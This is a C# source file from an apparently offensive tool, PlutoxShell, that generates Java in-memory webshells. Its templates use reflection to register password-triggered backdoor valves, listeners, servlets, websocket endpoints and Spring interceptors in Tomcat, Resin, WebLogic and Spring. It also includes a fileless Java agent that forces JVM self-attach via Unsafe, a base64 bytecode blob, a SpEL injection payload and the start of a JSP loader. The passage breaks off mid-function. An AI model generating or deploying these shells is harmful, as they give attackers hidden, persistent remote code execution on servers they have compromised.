using System.Text;

namespace PlutoxShell.Builtin.Native.Features.Generators;

/// <summary>容器、上下文、JDK JavaX、JSP/JSPX 与 Agent 源码拼装。</summary>
internal static class MsmapTemplates
{
    internal static string JavaSource(MsmapOptions options)
    {
        if (options.Model == "javax")
        {
            return MsmapTemplateData.JavaxTemplate()
                .Replace("{password}", JavaEscape(options.Password), StringComparison.Ordinal)
                .Replace("{decoder}", MsmapPayloadTemplates.Decoder(options, true), StringComparison.Ordinal)
                .Replace("{stub}", MsmapPayloadTemplates.Stub(options, true), StringComparison.Ordinal)
                .Replace("{{", "{", StringComparison.Ordinal)
                .Replace("}}", "}", StringComparison.Ordinal);
        }

        var model = Model(options).Replace("__PASSWORD__", JavaEscape(options.Password), StringComparison.Ordinal);
        return model.Replace("__COMMON__", Common, StringComparison.Ordinal)
            .Replace("__CONTEXT__", Context(options.Container), StringComparison.Ordinal)
            .Replace("__DECODER__", MsmapPayloadTemplates.Decoder(options), StringComparison.Ordinal)
            .Replace("__STUB__", MsmapPayloadTemplates.Stub(options), StringComparison.Ordinal);
    }

    internal static string JavaEscape(string value)
    {
        var text = new StringBuilder(value.Length);
        foreach (var ch in value)
        {
            text.Append(ch switch
            {
                '\\' => "\\\\",
                '"' => "\\\"",
                '\r' => "\\r",
                '\n' => "\\n",
                '\t' => "\\t",
                '\b' => "\\b",
                '\f' => "\\f",
                _ when ch < 0x20 || ch > 0x7e => $"\\u{(int)ch:x4}",
                _ => ch.ToString(),
            });
        }
        return text.ToString();
    }

    private static string Model(MsmapOptions options) => (options.Container, options.Model) switch
    {
        ("tomcat", "valve") => TomcatValve,
        ("tomcat", "listener") => TomcatListener,
        ("tomcat", "servlet") => TomcatServlet,
        ("tomcat", "wsfilter") => TomcatWsFilter,
        ("resin", "listener") => ResinListener,
        ("weblogic", "listener") => WeblogicListener,
        ("spring", "interceptor") => SpringInterceptor,
        ("spring", "handler") => SpringHandler,
        _ => throw new InvalidOperationException("未知容器模型"),
    };

    private const string Common = """
        private static Object lock = new Object();

        private Field getField(Object obj, String fieldName) {
            Class clazz;
            Field field = null;
            if (obj == null) return null;
            clazz = obj instanceof Class ? (Class) obj : obj.getClass();
            while (clazz != null) {
                try { field = clazz.getDeclaredField(fieldName); clazz = null; }
                catch (NoSuchFieldException e) { clazz = clazz.getSuperclass(); }
            }
            if (field != null) {
                try {
                    Field mf = Field.class.getDeclaredField("modifiers");
                    mf.setAccessible(true);
                    mf.setInt(field, field.getModifiers() & ~Modifier.FINAL);
                    field.setAccessible(true);
                } catch (Exception e) {}
            }
            return field;
        }

        private Object getFieldValue(Object obj, String fieldName) {
            Field field = obj instanceof Field ? (Field) obj : getField(obj, fieldName);
            try { return field.get(obj); } catch (IllegalAccessException e) { return null; }
        }

        private Method getMethodX(Class clazz, String methodName, int num) {
            Method[] methods = clazz.getDeclaredMethods();
            for (Method method : methods) {
                if (method.getName().equals(methodName) && method.getParameterTypes().length == num) return method;
            }
            return null;
        }

        private Method getMethod(Class clazz, String methodName, Class... args) {
            Method method = null;
            while (clazz != null) {
                try { method = clazz.getDeclaredMethod(methodName, args); clazz = null; }
                catch (NoSuchMethodException e) { clazz = clazz.getSuperclass(); }
            }
            return method;
        }

        private Object invokeMethod(Object obj, String methodName, Object... args) {
            ArrayList clazzs = new ArrayList();
            if (args != null) {
                for (int i=0; i<args.length; i++) clazzs.add(args[i] == null ? null : args[i].getClass());
            }
            Method method = getMethod(obj.getClass(), methodName, (Class[]) clazzs.toArray(new Class[]{}));
            try { method.setAccessible(true); return method.invoke(obj, args); }
            catch (Exception e) { return null; }
        }

        private ClassLoader getLoader() { return Thread.currentThread().getContextClassLoader(); }

        private byte[] b64decode(String payload) {
            Class base64;
            byte[] bytes = null;
            try {
                base64 = Class.forName("java.util.Base64");
                bytes = (byte[]) invokeMethod(getMethod(base64, "getDecoder").invoke(base64), "decode", payload);
            } catch (ClassNotFoundException e) {
                try {
                    base64 = Class.forName("sun.misc.BASE64Decoder");
                    bytes = (byte[]) invokeMethod(base64.newInstance(), "decodeBuffer", payload);
                } catch (Exception ex) {}
            } catch (Exception ex) {}
            return bytes;
        }
    """;

    private static string Context(string container) => container switch
    {
        "tomcat" => """
            private Object getStandardContext() throws Exception {
                Object standardContext = invokeMethod(getFieldValue(getLoader(), "resources"), "getContext");
                if (standardContext != null) return standardContext;
                Class registry = Class.forName("org.apache.tomcat.util.modeler.Registry");
                Object mbeanServer = invokeMethod(getMethodX(registry, "getRegistry", 2).invoke(registry, null, null), "getMBeanServer");
                Object mbsInterceptor = getFieldValue(mbeanServer, "mbsInterceptor");
                Object repository = getFieldValue(mbsInterceptor, "repository");
                HashMap domainTb = (HashMap) getFieldValue(repository, "domainTb");
                HashMap catalina = (HashMap) domainTb.get("Catalina");
                Object nonLoginAuthenticator = null;
                Iterator<String> keySet = catalina.keySet().iterator();
                while(keySet.hasNext()) {
                    String key = keySet.next();
                    if (key.contains("NonLoginAuthenticator")) { nonLoginAuthenticator = catalina.get(key); break; }
                }
                Object object = getFieldValue(nonLoginAuthenticator, "object");
                Object resource = getFieldValue(object, "resource");
                return getFieldValue(resource, "context");
            }
        """,
        "resin" => """
            private Object getWebApp() throws Exception {
                Class servletInvocation = Class.forName("com.caucho.server.dispatch.ServletInvocation");
                Object contextRequest = getMethod(servletInvocation, "getContextRequest").invoke(servletInvocation);
                return getMethod(contextRequest.getClass(), "getWebApp").invoke(contextRequest);
            }
        """,
        "weblogic" => """
            private Object getWebAppServletContext() throws Exception {
                Object workEntry = getFieldValue(Thread.currentThread(), "workEntry");
                Object wm = getFieldValue(workEntry, "wm");
                Object runtimeAccess = getFieldValue(wm, "runtimeAccess");
                Iterator mBeanImpls = ((java.util.concurrent.ConcurrentMap) getFieldValue(runtimeAccess, "configToRuntimeBean")).entrySet().iterator();
                while (mBeanImpls.hasNext()) {
                    Map.Entry mBeanImpl = (Map.Entry) mBeanImpls.next();
                    try {
                        if (getFieldValue(mBeanImpl.getKey(), "_ContextPath").equals(pattern))
                            return getFieldValue(mBeanImpl.getValue(), "context");
                    } catch (Exception e) {}
                }
                return null;
            }
        """,
        "spring" => """
            private Object getWebApplicationContext() throws Exception {
                Class requestContextHolder = Class.forName("org.springframework.web.context.request.RequestContextHolder");
                Object servletRequestAttributes = getMethodX(requestContextHolder, "currentRequestAttributes", 0).invoke(requestContextHolder);
                Object request = getMethodX(servletRequestAttributes.getClass(), "getRequest", 0).invoke(servletRequestAttributes);
                Class requestContextUtils = Class.forName("org.springframework.web.servlet.support.RequestContextUtils");
                return getMethodX(requestContextUtils, "findWebApplicationContext", 1).invoke(requestContextUtils, request);
            }
        """,
        _ => "",
    };

    private const string TomcatValve = """
    import java.lang.reflect.*;
    import java.util.*;

    public class TomcatValve implements InvocationHandler {
        private static String password = "__PASSWORD__";
        private static Object nextvalve = null;
    __COMMON__
    __CONTEXT__
    __DECODER__
    __STUB__
        private void hook(Object request, Object response) throws Exception {
            String payload = (String) invokeMethod(request, "getParameter", password);
            stub(payload, request, response);
        }

        @Override
        public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
            String methodName = method.getName();
            if (methodName.equals("invoke")) {
                Object request = args[0], response = args[1];
                hook(request, response);
                Method invoke = getMethodX(nextvalve.getClass(), "invoke", 2);
                invoke.setAccessible(true);
                invoke.invoke(nextvalve, request, response);
            } else if (methodName.equals("setNext")) nextvalve = args[0];
            else if (methodName.equals("getNext")) return nextvalve;
            else if (methodName.equals("toString")) return this.getClass().getName();
            else if (methodName.equals("isAsyncSupported")) return false;
            return null;
        }

        private void addValve(Object proxyObject) throws Exception {
            Object context = getStandardContext();
            Object pipeline = invokeMethod(context, "getPipeline");
            getMethodX(pipeline.getClass(), "addValve", 1).invoke(pipeline, proxyObject);
        }

        public TomcatValve() {
            synchronized(lock) {
                Class valveClass = null;
                try { valveClass = Class.forName("org.apache.catalina.Valve"); } catch (ClassNotFoundException e) {}
                if (valveClass != null) {
                    Object proxyObject = Proxy.newProxyInstance(getLoader(), new Class[]{valveClass}, this);
                    try { addValve(proxyObject); } catch (Exception e) {}
                }
            }
        }
        static { new TomcatValve(); }
    }
    """;

    private const string TomcatListener = """
    import java.lang.reflect.*;
    import java.util.*;

    public class TomcatListener implements InvocationHandler {
        private static String password = "__PASSWORD__";
    __COMMON__
    __CONTEXT__
    __DECODER__
    __STUB__
        private void hook(Object servletRequestEvent) throws Exception {
            Object servletRequest = invokeMethod(servletRequestEvent, "getServletRequest");
            Object request = getFieldValue(servletRequest, "request");
            Object response = invokeMethod(request, "getResponse");
            String payload = (String) invokeMethod(servletRequest, "getParameter", password);
            stub(payload, request, response);
        }
        @Override
        public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
            if (method.getName().equals("requestInitialized")) hook(args[0]);
            return null;
        }
        private void addListener(Object proxyObject) throws Exception {
            Object context = getStandardContext();
            for (Object listener : (Object[]) invokeMethod(context, "getApplicationEventListeners"))
                if (listener instanceof Proxy) return;
            getMethodX(context.getClass(), "addApplicationEventListener", 1).invoke(context, proxyObject);
        }
        public TomcatListener() {
            synchronized(lock) {
                Class servletRequestListener = null;
                try { servletRequestListener = Class.forName("javax.servlet.ServletRequestListener"); }
                catch (ClassNotFoundException e) {
                    try { servletRequestListener = Class.forName("jakarta.servlet.ServletRequestListener"); } catch (ClassNotFoundException ex) {}
                }
                if (servletRequestListener != null) {
                    Object proxyObject = Proxy.newProxyInstance(getLoader(), new Class[]{servletRequestListener}, this);
                    try { addListener(proxyObject); } catch (Exception e) {}
                }
            }
        }
        static { new TomcatListener(); }
    }
    """;

    private const string TomcatServlet = """
    import java.lang.reflect.*;
    import java.util.*;

    public class TomcatServlet implements InvocationHandler {
        private static String pattern = "*.xml";
        private static String password = "__PASSWORD__";
    __COMMON__
    __CONTEXT__
    __DECODER__
    __STUB__
        private void hook(Object servletRequest, Object servletResponse) throws Exception {
            String payload = (String) invokeMethod(servletRequest, "getParameter", password);
            stub(payload, servletRequest, servletResponse);
        }
        @Override
        public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
            if (method.getName().equals("service")) hook(args[0], args[1]);
            return null;
        }
        private void addSevlet(Object proxyObject) throws Exception {
            Object context = getStandardContext();
            Object wrapper = invokeMethod(context, "createWrapper");
            String name = this.getClass().getName();
            invokeMethod(wrapper, "setServletName", name);
            invokeMethod(wrapper, "setLoadOnStartupString", "1");
            getField(wrapper, "instance").set(wrapper, proxyObject);
            invokeMethod(wrapper, "setServletClass", proxyObject.getClass().getName());
            getMethodX(context.getClass(), "addChild", 1).invoke(context, wrapper);
            getMethodX(context.getClass(), "addServletMappingDecoded", 3).invoke(context, pattern, name, false);
        }
        public TomcatServlet() {
            synchronized(lock) {
                Class servletClass = null;
                try { servletClass = Class.forName("javax.servlet.Servlet"); }
                catch (ClassNotFoundException e) {
                    try { servletClass = Class.forName("jakarta.servlet.Servlet"); } catch (ClassNotFoundException ex) {}
                }
                if (servletClass != null) {
                    Object proxyObject = Proxy.newProxyInstance(getLoader(), new Class[]{servletClass}, this);
                    try { addSevlet(proxyObject); } catch (Exception e) {}
                }
            }
        }
        static { new TomcatServlet(); }
    }
    """;

    private const string TomcatWsFilter = """
    import javax.servlet.ServletContext;
    import javax.websocket.*;
    import javax.websocket.server.ServerContainer;
    import javax.websocket.server.ServerEndpointConfig;
    import java.lang.reflect.*;
    import java.util.*;

    public class TomcatWsFilter extends Endpoint implements MessageHandler.Whole<String> {
        private static String password = "/__PASSWORD__";
        private static Session session = null;
    __COMMON__
    __CONTEXT__
    __DECODER__
    __STUB__
        @Override
        public void onOpen(Session s, EndpointConfig epc) { session = s; s.addMessageHandler(this); }
        @Override
        public void onMessage(String m) {
            try { session.getBasicRemote().sendText(stub(m, null, null)); }
            catch (Exception e) { try { session.getBasicRemote().sendText(e.toString()); } catch (Exception ex) {} }
        }
        private void addWsFilter() throws Exception {
            ServletContext servletContext = (ServletContext) invokeMethod(getStandardContext(), "getServletContext");
            ServerEndpointConfig configEndpoint = ServerEndpointConfig.Builder.create(TomcatWsFilter.class, password).build();
            ServerContainer container = (ServerContainer) servletContext.getAttribute(ServerContainer.class.getName());
            if (servletContext.getAttribute(password) == null) {
                container.addEndpoint(configEndpoint);
                servletContext.setAttribute(password, password);
            }
        }
        public TomcatWsFilter() {
            synchronized(lock) { try { addWsFilter(); } catch (Exception e) {} }
        }
        static { new TomcatWsFilter(); }
    }
    """;

    private const string ResinListener = """
    import java.lang.reflect.*;
    import java.util.*;

    public class ResinListener implements InvocationHandler {
        private static String password = "__PASSWORD__";
    __COMMON__
    __CONTEXT__
    __DECODER__
    __STUB__
        private void hook(Object servletRequestEvent) throws Exception {
            Object servletRequest = invokeMethod(servletRequestEvent, "getServletRequest");
            Object servletResponse = invokeMethod(servletRequest, "getResponse");
            String payload = (String) invokeMethod(servletRequest, "getParameter", password);
            stub(payload, servletRequest, servletResponse);
        }
        @Override
        public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
            if (method.getName().equals("requestInitialized")) hook(args[0]);
            return null;
        }
        private void addListener(Object proxyObject) throws Exception {
            Object webApp = getWebApp();
            ArrayList<?> listeners = (ArrayList<?>) getFieldValue(webApp, "_requestListeners");
            for (Object listener: listeners) if (listener instanceof Proxy) return;
            Class WebApp = webApp.getClass();
            if (WebApp.getName() == "com.caucho.server.webapp.Application") WebApp = WebApp.getSuperclass();
            Method addListenerObject = getMethodX(WebApp, "addListenerObject", 2);
            addListenerObject.setAccessible(true);
            addListenerObject.invoke(webApp, proxyObject, true);
        }
        public ResinListener() {
            synchronized(lock) {
                Class servletRequestListener = null;
                try { servletRequestListener = Class.forName("javax.servlet.ServletRequestListener"); } catch (ClassNotFoundException e) {}
                if (servletRequestListener != null) {
                    Object proxyObject = Proxy.newProxyInstance(getLoader(), new Class[]{servletRequestListener}, this);
                    try { addListener(proxyObject); } catch (Exception e) {}
                }
            }
        }
        static { new ResinListener(); }
    }
    """;

    private const string WeblogicListener = """
    import java.lang.reflect.*;
    import java.util.*;

    public class WeblogicListener implements InvocationHandler {
        private static String pattern = "/bea_wls_internal";
        private static String password = "__PASSWORD__";
    __COMMON__
    __CONTEXT__
    __DECODER__
    __STUB__
        private void hook(Object servletRequestEvent) throws Exception {
            Object servletRequest = invokeMethod(servletRequestEvent, "getServletRequest");
            Object response = invokeMethod(servletRequest, "getResponse");
            String payload = (String) invokeMethod(servletRequest, "getParameter", password);
            stub(payload, servletRequest, response);
        }
        @Override
        public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
            if (method.getName().equals("requestInitialized")) hook(args[0]);
            return null;
        }
        private void addListener(Object proxyObject) throws Exception {
            Object context = getWebAppServletContext();
            Object eventsManager = invokeMethod(context, "getEventsManager");
            List requestListeners = (List) getFieldValue(eventsManager, "requestListeners");
            for (Object listener: requestListeners) if (listener instanceof Proxy) return;
            requestListeners.add(0, proxyObject);
            Field hasRequestListeners = getField(eventsManager, "hasRequestListeners");
            hasRequestListeners.set(eventsManager, true);
        }
        public WeblogicListener() {
            synchronized(lock) {
                Class servletRequestListener = null;
                try { servletRequestListener = Class.forName("javax.servlet.ServletRequestListener"); } catch (ClassNotFoundException e) {}
                if (servletRequestListener != null) {
                    Object proxyObject = Proxy.newProxyInstance(getLoader(), new Class[]{servletRequestListener}, this);
                    try { addListener(proxyObject); } catch (Exception e) {}
                }
            }
        }
        static { new WeblogicListener(); }
    }
    """;

    private const string SpringInterceptor = """
    import java.lang.reflect.*;
    import java.util.*;

    public class SpringInterceptor implements InvocationHandler {
        private static String password = "__PASSWORD__";
    __COMMON__
    __CONTEXT__
    __DECODER__
    __STUB__
        private void hook(Object request, Object response) throws Exception {
            String payload = (String) invokeMethod(request, "getParameter", password);
            stub(payload, request, response);
        }
        @Override
        public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
            if (method.getName() == "preHandle") hook(args[0], args[1]);
            return true;
        }
        private void addInterceptor(Object proxyObject) throws Exception {
            Class requestMappingHandlerMapping = Class.forName("org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping");
            Object mapping = invokeMethod(getWebApplicationContext(), "getBean", requestMappingHandlerMapping);
            ArrayList adaptedInterceptors = (ArrayList) getFieldValue(mapping, "adaptedInterceptors");
            for (Object adaptedInterceptor : adaptedInterceptors) if (adaptedInterceptor instanceof Proxy) return;
            adaptedInterceptors.add(proxyObject);
        }
        public SpringInterceptor() {
            synchronized(lock) {
                Class interceptorClass = null;
                try { interceptorClass = Class.forName("org.springframework.web.servlet.HandlerInterceptor"); } catch (ClassNotFoundException e) {}
                if (interceptorClass != null) {
                    Object proxyObject = Proxy.newProxyInstance(getLoader(), new Class[]{interceptorClass}, this);
                    try { addInterceptor(proxyObject); } catch (Exception e) {}
                }
            }
        }
        static { new SpringInterceptor(); }
    }
    """;

    private const string SpringHandler = """
    import org.springframework.web.server.ServerWebExchange;
    import java.lang.reflect.*;
    import java.util.*;
    import java.util.function.Function;

    public class SpringHandler {
        private static String password = "__PASSWORD__";
    __COMMON__
    __DECODER__
    __STUB__
        public synchronized <T> T hook(ServerWebExchange request) throws Exception {
            Class ServerWebExchange = Class.forName("org.springframework.web.server.ServerWebExchange");
            Object mono = getMethodX(ServerWebExchange, "getFormData", 0).invoke(request);
            Class Mono = Class.forName("reactor.core.publisher.Mono");
            Method flatMap = getMethodX(Mono, "flatMap", 1);
            Function transformer = reqbody -> {
                Object resbody = null;
                try {
                    Class MultiValueMap = Class.forName("org.springframework.util.MultiValueMap");
                    String payload = (String) getMethodX(MultiValueMap, "getFirst", 1).invoke(reqbody, password);
                    String result = stub(payload, null, null);
                    if (result == null) result = "";
                    resbody = getMethodX(Mono, "just", 1).invoke(Mono, result);
                } catch (Exception e) {}
                return resbody;
            };
            Object resbody = flatMap.invoke(mono, transformer);
            Class HttpStatus = Class.forName("org.springframework.http.HttpStatus");
            Class ResponseEntity = Class.forName("org.springframework.http.ResponseEntity");
            Object OK = getFieldValue(HttpStatus, "OK");
            Constructor responseEntity = ResponseEntity.getConstructor(Object.class, HttpStatus);
            return (T) responseEntity.newInstance(resbody, OK);
        }
        public SpringHandler() {}
        public SpringHandler(Object requestMappingHandlerMapping, String path) throws Exception {
            Class requestMappingInfo = Class.forName("org.springframework.web.reactive.result.method.RequestMappingInfo");
            Method mPaths = requestMappingInfo.getMethod("paths", String[].class);
            Method registerHandlerMethod = getMethodX(requestMappingHandlerMapping.getClass(), "registerHandlerMethod", 3);
            registerHandlerMethod.setAccessible(true);
            registerHandlerMethod.invoke(requestMappingHandlerMapping, new SpringHandler(),
                getMethodX(SpringHandler.class, "hook", 1),
                invokeMethod(mPaths.invoke(null, new Object[]{new String[]{path}}), "build"));
        }
        public static String addHandler(Object requestMappingHandlerMapping, String path) {
            try { new SpringHandler(requestMappingHandlerMapping, path); } catch (Exception e) {}
            return "addHandler";
        }
    }
    """;

    private const string AgentBootstrapBase64 = "yv66vgAAADQAhQoAAgADBwAEDAAFAAYBABBqYXZhL2xhbmcvT2JqZWN0AQAGPGluaXQ+AQADKClWBwAIAQAiamF2YS9sYW5nL0lsbGVnYWxBcmd1bWVudEV4Y2VwdGlvbggACgEAE+e8uuWwkSBBZ2VudCDlj4LmlbAKAAcADAwABQANAQAVKExqYXZhL2xhbmcvU3RyaW5nOylWCgAPABAHABEMABIAEwEAEGphdmEvbGFuZy9TdHJpbmcBAAdpbmRleE9mAQAEKEkpSQgAFQEAGEFnZW50IOWPguaVsOagvOW8j+aXoOaViAoADwAXDAAYABkBAAlzdWJzdHJpbmcBABYoSUkpTGphdmEvbGFuZy9TdHJpbmc7CgAPABsMABgAHAEAFShJKUxqYXZhL2xhbmcvU3RyaW5nOwcAHgEAF0FnZW50RmlsZWxlc3MkQm9vdHN0cmFwCgAgACEHACIMACMAJAEAD2phdmEvbGFuZy9DbGFzcwEADmdldENsYXNzTG9hZGVyAQAZKClMamF2YS9sYW5nL0NsYXNzTG9hZGVyOwoAJgAnBwAoDAApACoBABVqYXZhL2xhbmcvQ2xhc3NMb2FkZXIBABNnZXRSZXNvdXJjZUFzU3RyZWFtAQApKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9pby9JbnB1dFN0cmVhbTsHACwBAB1qYXZhL2lvL0ZpbGVOb3RGb3VuZEV4Y2VwdGlvbgoAKwAMBwAvAQAdamF2YS9pby9CeXRlQXJyYXlPdXRwdXRTdHJlYW0KAC4AAwoAMgAzBwA0DAA1ADYBABNqYXZhL2lvL0lucHV0U3RyZWFtAQAEcmVhZAEABShbQilJCgAuADgMADkAOgEABXdyaXRlAQAHKFtCSUkpVgoALgA8DAA9AD4BAAt0b0J5dGVBcnJheQEABCgpW0IKADIAQAwAQQAGAQAFY2xvc2UHAEMBABNqYXZhL2xhbmcvVGhyb3dhYmxlCgBCAEUMAEYARwEADWFkZFN1cHByZXNzZWQBABgoTGphdmEvbGFuZy9UaHJvd2FibGU7KVYLAEkASgcASwwATABNAQAkamF2YS9sYW5nL2luc3RydW1lbnQvSW5zdHJ1bWVudGF0aW9uAQATZ2V0QWxsTG9hZGVkQ2xhc3NlcwEAFCgpW0xqYXZhL2xhbmcvQ2xhc3M7CgAgAE8MAFAAUQEAB2dldE5hbWUBABQoKUxqYXZhL2xhbmcvU3RyaW5nOwoADwBTDABUAFUBAAZlcXVhbHMBABUoTGphdmEvbGFuZy9PYmplY3Q7KVoHAFcBACBqYXZhL2xhbmcvQ2xhc3NOb3RGb3VuZEV4Y2VwdGlvbgoAVgAMBwBaAQAkamF2YS9sYW5nL2luc3RydW1lbnQvQ2xhc3NEZWZpbml0aW9uCgBZAFwMAAUAXQEAFihMamF2YS9sYW5nL0NsYXNzO1tCKVYLAEkAXwwAYABhAQAPcmVkZWZpbmVDbGFzc2VzAQAqKFtMamF2YS9sYW5nL2luc3RydW1lbnQvQ2xhc3NEZWZpbml0aW9uOylWCABjAQASbXNtYXAuYWdlbnQuc3RhdHVzCABlAQAHc3VjY2VzcwoAZwBoBwBpDABqAGsBABBqYXZhL2xhbmcvU3lzdGVtAQALc2V0UHJvcGVydHkBADgoTGphdmEvbGFuZy9TdHJpbmc7TGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvU3RyaW5nOwoAQgBtDABuAFEBAAh0b1N0cmluZwcAcAEAH2phdmEvbGFuZy9JbGxlZ2FsU3RhdGVFeGNlcHRpb24IAHIBABtNU01BUCBBZ2VudCDph43lrprkuYnlpLHotKUKAG8AdAwABQB1AQAqKExqYXZhL2xhbmcvU3RyaW5nO0xqYXZhL2xhbmcvVGhyb3dhYmxlOylWAQAEQ29kZQEAD0xpbmVOdW1iZXJUYWJsZQEACWFnZW50bWFpbgEAOyhMamF2YS9sYW5nL1N0cmluZztMamF2YS9sYW5nL2luc3RydW1lbnQvSW5zdHJ1bWVudGF0aW9uOylWAQANU3RhY2tNYXBUYWJsZQcAfAEAAltCBwB+AQASW0xqYXZhL2xhbmcvQ2xhc3M7AQAKU291cmNlRmlsZQEAEkFnZW50RmlsZWxlc3MuamF2YQEADElubmVyQ2xhc3NlcwcAgwEADUFnZW50RmlsZWxlc3MBAAlCb290c3RyYXAAIQAdAAIAAAAAAAIAAQAFAAYAAQB2AAAAHQABAAEAAAAFKrcAAbEAAAABAHcAAAAGAAEAAAAGAAkAeAB5AAEAdgAAAnEACAALAAABKSrHAA27AAdZEgm3AAu/KhAKtgAOPRydAA27AAdZEhS3AAu/KgMctgAWTiocBGC2ABo6BBIdtgAfGQS2ACU6BhkGxwANuwArWRkEtwAtv7sALlm3ADA6BxEgALwIOggZBhkItgAxWTYJmwAQGQcZCAMVCbYAN6f/6RkHtgA7OgUZBsYAJhkGtgA/pwAeOgcZBsYAFBkGtgA/pwAMOggZBxkItgBEGQe/AToGK7kASAEAOgcZB742CAM2CRUJFQiiACMZBxUJMjoKGQq2AE4ttgBSmQAKGQo6BqcACYQJAaf/3BkGxwAMuwBWWS23AFi/KwS9AFlZA7sAWVkZBhkFtwBbU7kAXgIAEmISZLgAZlenABlNEmIstgBsuABmV7sAb1kScSy3AHO/sQADAD8AfwCMAEIAkwCYAJsAQgAAAQ8BEgBCAAIAdwAAAGYAGQAAAAkADgAKABUACwAjAAwAKgANADMADwA/ABAATgARAFcAEgBeABQAeAAVAH8AFgCMAA8ApwAXAKoAGADIABkA2wAYAOEAGwDvABwBBwAdAQ8AIQESAB4BEwAfAR0AIAEoACIAegAAALIADw78ABQB/wAqAAcHAA8HAEkBBwAPBwAPAAcAMgAA/QAPBwAuBwB7/AAZAf8AEwAHBwAPBwBJAQcADwcADwAHADIAAQcAQv8ADgAIBwAPBwBJAQcADwcADwAHADIHAEIAAQcAQgj/AAIABgcADwcASQEHAA8HAA8HAHsAAP8AEgAKBwAPBwBJAQcADwcADwcAewcAIAcAfQEBAAAg+AAFDf8AIgACBwAPBwBJAAEHAEIVAAIAfwAAAAIAgACBAAAACgABAB0AggCEAAk=";

    internal static string AgentSource(string internalClassName, byte[] classBytes) => $$"""
    import java.io.*;
    import java.lang.instrument.*;
    import java.util.*;
    import java.util.jar.*;
    import com.sun.tools.attach.VirtualMachine;

    /** JDK JavaX 的无外部编译器注入引导，CLASS 内容由当前 HttpServlet 生成结果嵌入。 */
    public class AgentFileless {
        private static String className = "{{internalClassName.Replace('/', '.')}}";
        private static String classBody = "{{Convert.ToBase64String(classBytes)}}";
        private static String bootstrapBody = "{{AgentBootstrapBase64}}";

        public static void agentmain(String arguments, Instrumentation instrumentation) {
            Bootstrap.agentmain(arguments, instrumentation);
        }

        /** 独立初始化的代理入口，避免系统类加载器再次触发外层自 attach。 */
        public static class Bootstrap {
            public static void agentmain(String arguments, Instrumentation instrumentation) {
                try {
                    if (arguments == null) throw new IllegalArgumentException("缺少 Agent 参数");
                    int separator = arguments.indexOf('\n');
                    if (separator <= 0) throw new IllegalArgumentException("Agent 参数格式无效");
                    String targetName = arguments.substring(0, separator);
                    String resourceName = arguments.substring(separator + 1);
                    byte[] bytes;
                    try (InputStream input = Bootstrap.class.getClassLoader().getResourceAsStream(resourceName)) {
                        if (input == null) throw new FileNotFoundException(resourceName);
                        ByteArrayOutputStream output = new ByteArrayOutputStream();
                        byte[] buffer = new byte[8192];
                        int count;
                        while ((count = input.read(buffer)) >= 0) output.write(buffer, 0, count);
                        bytes = output.toByteArray();
                    }
                    Class<?> target = null;
                    for (Class<?> candidate : instrumentation.getAllLoadedClasses()) {
                        if (candidate.getName().equals(targetName)) { target = candidate; break; }
                    }
                    if (target == null) throw new ClassNotFoundException(targetName);
                    instrumentation.redefineClasses(new ClassDefinition(target, bytes));
                    System.setProperty("msmap.agent.status", "success");
                } catch (Throwable error) {
                    System.setProperty("msmap.agent.status", error.toString());
                    throw new IllegalStateException("MSMAP Agent 重定义失败", error);
                }
            }
        }

        /** HotSpot 在 VM 启动时缓存自附加开关，需与原生成器一样同步更新运行时标志。 */
        private void enableAttachSelf() {
            System.setProperty("jdk.attach.allowAttachSelf", "true");
            try {
                java.lang.reflect.Field theUnsafe = sun.misc.Unsafe.class.getDeclaredField("theUnsafe");
                theUnsafe.setAccessible(true);
                sun.misc.Unsafe unsafe = (sun.misc.Unsafe) theUnsafe.get(null);
                Class<?> clazz = Class.forName("sun.tools.attach.HotSpotVirtualMachine");
                java.lang.reflect.Field field = clazz.getDeclaredField("ALLOW_ATTACH_SELF");
                long fieldAddress = unsafe.staticFieldOffset(field);
                unsafe.putBoolean(clazz, fieldAddress, true);
            } catch (Exception e) {}
        }

        public AgentFileless() {
            File jar = null;
            VirtualMachine vm = null;
            try {
                Manifest manifest = new Manifest();
                manifest.getMainAttributes().put(Attributes.Name.MANIFEST_VERSION, "1.0");
                manifest.getMainAttributes().putValue("Agent-Class", "AgentFileless$Bootstrap");
                manifest.getMainAttributes().putValue("Can-Redefine-Classes", "true");
                jar = File.createTempFile("msmap-agent", ".jar");
                String targetEntry = "msmap-target-" + UUID.randomUUID().toString() + ".class";
                try (JarOutputStream out = new JarOutputStream(new FileOutputStream(jar), manifest)) {
                    out.putNextEntry(new JarEntry("AgentFileless$Bootstrap.class"));
                    out.write(Base64.getDecoder().decode(bootstrapBody));
                    out.closeEntry();
                    out.putNextEntry(new JarEntry(targetEntry));
                    out.write(Base64.getDecoder().decode(classBody));
                    out.closeEntry();
                }
                enableAttachSelf();
                System.clearProperty("msmap.agent.status");
                vm = VirtualMachine.attach(java.lang.management.ManagementFactory.getRuntimeMXBean().getName().split("@")[0]);
                vm.loadAgent(jar.getAbsolutePath(), className + "\n" + targetEntry);
                String status = System.getProperty("msmap.agent.status");
                if (!"success".equals(status)) throw new IllegalStateException("Agent 执行失败：" + status);
            } catch (Exception e) { e.printStackTrace(); }
            finally {
                if (vm != null) try { vm.detach(); } catch (Exception e) {}
                if (jar != null) jar.delete();
            }
        }
        static { new AgentFileless(); }
    }
    """;

    internal static string SpringSpel(string classBase64) =>
        "#{T(org.springframework.cglib.core.ReflectUtils).defineClass('SpringHandler',T(org.springframework.util.Base64Utils).decodeFromString('" +
        classBase64 + "'),new javax.management.loading.MLet(new java.net.URL[0],T(java.lang.Thread).currentThread().getContextClassLoader())).addHandler(@requestMappingHandlerMapping, '/index')}";

    internal static string Jsp(string classBase64, bool xml)
    {
        const string loader = "class U extends ClassLoader{U(ClassLoader c){super(c);}public Class g(byte[] b){return super.defineClass(b,0,b.length);}}";
        const string decoder = "public byte[] d(String s){try{return java.util.Base64.getDecoder().decode(s);}catch(Throwable e){try{return (byte[])Class.forName(\"sun.misc.BASE64Decoder\").getMethod(\"decodeBuffer\",String.class).invoke(Class.forName(\"sun.misc.BASE64Decoder\").newInstance(),s);}catch(Throwable x){return null;}}}";
        if (xml)
